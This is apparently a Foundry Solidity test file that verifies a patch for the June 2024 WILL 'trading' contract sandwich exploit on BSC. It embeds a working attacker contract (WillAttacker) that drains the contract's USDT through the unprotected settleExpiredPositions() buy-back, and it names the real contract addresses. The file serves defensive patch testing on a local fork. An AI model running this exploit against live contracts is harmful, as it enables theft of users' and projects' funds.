// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the WILL "trading" (June 2024) settlement sandwich.
//
// The fix (patch/fix.diff): settleExpiredPositions() gets the contract's existing onlyOwner
// modifier, so outsiders can no longer fire the contract's slippage-free 1.8x USDT -> WILL
// buy-back inside their own sandwich. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/trading.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-06-Will_exp --match-path test/Will_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IRouterMin {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
}

interface ITrading {
    function placeSellOrder(uint256 usdtAmount, uint256 margin, uint256 minUsdtReceived) external;
    function updateExpiredOrders() external;
    function settleExpiredPositions(uint256 minTokensToReceive) external;
    function expiredNotClosedUSDT() external view returns (uint256);
}

ITrading constant TRADING = ITrading(0x566777eD780dbbe17c130AE97b9FbC0A3Ab829DF);
IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
IERC20Min constant WILL = IERC20Min(0xe38593e7F4f2411E0C0aB74589A7209681ab4B1d);
IRouterMin constant ROUTER = IRouterMin(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The DeFiHackLabs attack from test/Will_exp.sol (attack()), moved into its own contract so
/// it can run against both versions. The original's vm.warp(+20) sits between open() and
/// settleAndExit(); the test performs it between the two calls.
contract WillAttacker {
    function open() external {
        USDT.approve(address(TRADING), type(uint256).max);
        TRADING.placeSellOrder(71_000 ether, 0, 0);
        _swap(address(USDT), address(WILL), 88_000 ether);
    }

    function settleAndExit() external {
        TRADING.updateExpiredOrders();
        TRADING.settleExpiredPositions(0);
        _swap(address(WILL), address(USDT), WILL.balanceOf(address(this)));
    }

    /// Used only after the blocked settlement: sell the WILL bought in open() anyway.
    function unwind() external {
        _swap(address(WILL), address(USDT), WILL.balanceOf(address(this)));
    }

    function _swap(address a, address b, uint256 amount) internal {
        IERC20Min(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract WillPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x566777ed780dbbe17c130ae97b9fbc0a3ab829df.hex";
    uint256 constant CAPITAL = 180_000 ether;
    // trading.owner (storage slot 1) as read from BSC; the offline state dump does not
    // contain slot 1 because the original trace never reads it.
    address constant OWNER = 0x92fe75EB73583ef08f36e7aFde2A930Fc8eAA8B8;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_979_796);
        vm.label(address(TRADING), "trading");
    }

    function _applyPatch() internal {
        vm.etch(address(TRADING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (WillAttacker attacker) {
        attacker = new WillAttacker{salt: bytes32(uint256(0x3111))}();
        deal(address(USDT), address(attacker), CAPITAL);
    }

    /// Control: on the original code the sandwich nets the attacker ~52,434.57 USDT out of
    /// trading's USDT.
    function test_vulnerable_sandwichDrainsTreasury() public {
        uint256 tradingBefore = USDT.balanceOf(address(TRADING));
        uint256 tradingWillBefore = WILL.balanceOf(address(TRADING));
        WillAttacker attacker = _newAttacker();
        attacker.open();
        vm.warp(block.timestamp + 20);
        attacker.settleAndExit();
        emit log_named_decimal_uint("vulnerable: trading WILL before", tradingWillBefore, 18);
        emit log_named_decimal_uint("vulnerable: trading WILL after", WILL.balanceOf(address(TRADING)), 18);

        uint256 end = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT end", end, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", end - CAPITAL, 18);
        emit log_named_decimal_uint("vulnerable: trading USDT before", tradingBefore, 18);
        emit log_named_decimal_uint("vulnerable: trading USDT after", USDT.balanceOf(address(TRADING)), 18);
        assertGt(end, CAPITAL + 52_000 ether, "sandwich should net ~52,434 USDT");
    }

    /// The patched contract: the same attack reverts at settleExpiredPositions(); the forced
    /// buy-back never runs, trading keeps its USDT, and the attacker can only unwind at a loss.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 tradingBefore = USDT.balanceOf(address(TRADING));
        uint256 tradingWillBefore = WILL.balanceOf(address(TRADING));
        WillAttacker attacker = _newAttacker();

        attacker.open();
        uint256 tradingAfterOpen = USDT.balanceOf(address(TRADING));
        vm.warp(block.timestamp + 20);

        vm.expectRevert(bytes("")); // onlyOwner: require(msg.sender == owner) without a message
        attacker.settleAndExit();

        assertEq(USDT.balanceOf(address(TRADING)), tradingAfterOpen, "no USDT left trading in the settlement");
        assertEq(TRADING.expiredNotClosedUSDT(), 0, "settlement never armed or spent");

        // The attacker's best remaining move: sell the WILL it bought in open().
        attacker.unwind();
        uint256 end = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: attacker USDT end (after unwinding)", end, 18);
        emit log_named_decimal_uint("patched: attacker loss", CAPITAL - end, 18);
        emit log_named_decimal_uint("patched: trading USDT before", tradingBefore, 18);
        emit log_named_decimal_uint("patched: trading USDT after", USDT.balanceOf(address(TRADING)), 18);
        emit log_named_decimal_uint("patched: trading WILL before", tradingWillBefore, 18);
        emit log_named_decimal_uint("patched: trading WILL after", WILL.balanceOf(address(TRADING)), 18);
        assertLt(end, CAPITAL, "attacker must not profit");
        assertGe(USDT.balanceOf(address(TRADING)), tradingBefore, "trading's USDT is not drained");
    }

    /// The patch keeps expiry settlement working: an honest short expires, anyone can still run
    /// updateExpiredOrders(), outsiders cannot settle, and the owner settles with a real minimum.
    function test_patched_ownerSettlesExpiredShort() public {
        _applyPatch();
        vm.store(address(TRADING), bytes32(uint256(1)), bytes32(uint256(uint160(OWNER))));

        address alice = makeAddr("alice");
        deal(address(USDT), alice, 1_001 ether);
        vm.startPrank(alice);
        USDT.approve(address(TRADING), type(uint256).max);
        TRADING.placeSellOrder(1_000 ether, 1 ether, 0); // 1 USDT margin => ~4.8 h until expiry
        vm.stopPrank();

        vm.warp(block.timestamp + 5 hours);
        TRADING.updateExpiredOrders();
        assertEq(TRADING.expiredNotClosedUSDT(), 1_800 ether, "1.8 x 1,000 USDT armed");

        vm.prank(makeAddr("outsider"));
        vm.expectRevert(bytes(""));
        TRADING.settleExpiredPositions(0);

        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(WILL);
        uint256 minOut = ROUTER.getAmountsOut(1_800 ether, path)[1] * 90 / 100;
        uint256 usdtBefore = USDT.balanceOf(address(TRADING));
        uint256 willBefore = WILL.balanceOf(address(TRADING));

        vm.prank(OWNER);
        TRADING.settleExpiredPositions(minOut);

        uint256 bought = WILL.balanceOf(address(TRADING)) - willBefore;
        emit log_named_decimal_uint("patched: owner settlement spent USDT", usdtBefore - USDT.balanceOf(address(TRADING)), 18);
        emit log_named_decimal_uint("patched: owner settlement bought WILL", bought, 18);
        assertEq(usdtBefore - USDT.balanceOf(address(TRADING)), 1_800 ether, "settlement spends the armed amount");
        assertGe(bought, minOut, "owner's minimum is honoured");
        assertEq(TRADING.expiredNotClosedUSDT(), 0, "settlement cleared");
    }
}
